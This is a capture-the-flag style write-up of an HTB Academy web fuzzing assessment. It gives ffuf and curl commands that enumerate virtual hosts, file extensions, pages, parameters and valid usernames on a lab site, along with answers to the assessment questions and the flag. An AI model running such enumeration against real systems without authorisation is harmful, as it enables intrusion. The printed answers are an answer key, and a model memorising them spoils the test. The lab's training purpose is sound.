# HTB Academy — Web Fuzzing Skills Assessment Write-Up

## Scenario

You are given an online academy's IP address but have no further information about their website. As the first step of conducting a Penetration Test, you are expected to locate all pages and domains linked to their IP to enumerate the IP and domains properly.

Finally, you should do some fuzzing on pages you identify to see if any of them has any parameters that can be interacted with. If you do find active parameters, see if you can retrieve any data from them.

---

## Step 1: Add Target to /etc/hosts

```bash
sudo sh -c 'echo "TARGET_IP  academy.htb" >> /etc/hosts'
```

---

## Step 2: VHost Fuzzing

Find the default response size first:

```bash
curl -s http://academy.htb:PORT/ | wc -c
# Result: 985
```

Run VHost fuzzing:

```bash
ffuf -w ~/SecLists/Discovery/DNS/subdomains-top1million-5000.txt:FUZZ \
  -u http://academy.htb:PORT/ \
  -H 'Host: FUZZ.academy.htb' \
  -fs 985 -ic -c -s -v
```

> **Q1: What are all the sub-domains you can identify?**
> ✅ `archive faculty test`

Add all to `/etc/hosts`:

```bash
sudo sh -c 'echo "TARGET_IP  archive.academy.htb" >> /etc/hosts'
sudo sh -c 'echo "TARGET_IP  faculty.academy.htb" >> /etc/hosts'
sudo sh -c 'echo "TARGET_IP  test.academy.htb" >> /etc/hosts'
```

---

## Step 3: Extension Fuzzing

Run on each VHost to find accepted file extensions:

```bash
ffuf -w ~/SecLists/Discovery/Web-Content/web-extensions.txt:FUZZ \
  -u http://faculty.academy.htb:PORT/indexFUZZ -ic -c -s -v
```

| VHost | Extensions |
|---|---|
| faculty | `.php`, `.phps`, `.php7` |
| archive | `.php`, `.phps` |
| test | `.php`, `.phps` |

> **Q2: What are the different extensions accepted by the domains?**
> ✅ `php phps php7`

---

## Step 4: Recursive Page Fuzzing

```bash
ffuf -w ~/SecLists/Discovery/Web-Content/directory-list-2.3-small.txt:FUZZ \
  -u http://faculty.academy.htb:PORT/FUZZ \
  -recursion -recursion-depth 1 \
  -e .php,.php7 -ic -c -fs 0,284 -v -s
```

Found `/courses/linux-security.php7` → returns **"You don't have access!"**

> **Q3: What is the full page URL?**
> ✅ `http://faculty.academy.htb:PORT/courses/linux-security.php7`

---

## Step 5: Parameter Fuzzing — GET

```bash
curl -s http://faculty.academy.htb:PORT/courses/linux-security.php7 | wc -c
# Result: 774
```

```bash
ffuf -w ~/SecLists/Discovery/Web-Content/burp-parameter-names.txt:FUZZ \
  -u "http://faculty.academy.htb:PORT/courses/linux-security.php7?FUZZ=key" \
  -fs 774 -ic -c -s -v
```

Found: `user`

---

## Step 6: Parameter Fuzzing — POST

```bash
ffuf -w ~/SecLists/Discovery/Web-Content/burp-parameter-names.txt:FUZZ \
  -u http://faculty.academy.htb:PORT/courses/linux-security.php7 \
  -X POST -d 'FUZZ=key' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -fs 774 -ic -c -s -v
```

Found: `user`, `username`

> **Q4: What are the parameters accepted by the page?**
> ✅ `user, username`

---

## Step 7: Value Fuzzing

Find the default response size for invalid users:

```bash
curl -s http://faculty.academy.htb:PORT/courses/linux-security.php7 \
  -X POST -d 'username=testblabla' \
  -H 'Content-Type: application/x-www-form-urlencoded' | wc -c
# Result: 781
```

Fuzz with a large username wordlist:

```bash
ffuf -w ~/SecLists/Usernames/xato-net-10-million-usernames.txt:FUZZ \
  -u http://faculty.academy.htb:PORT/courses/linux-security.php7 \
  -X POST -d 'username=FUZZ' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -fs 781 -ic -c -s -v
```

Found: `harry`

---

## Step 8: Retrieve the Flag

```bash
curl -s http://faculty.academy.htb:PORT/courses/linux-security.php7 \
  -X POST -d 'username=harry' \
  -H 'Content-Type: application/x-www-form-urlencoded'
```

> **Q5: What is the content of the flag?**
> ✅ `HTB{w3b_fuzz1n6_m4573r}`
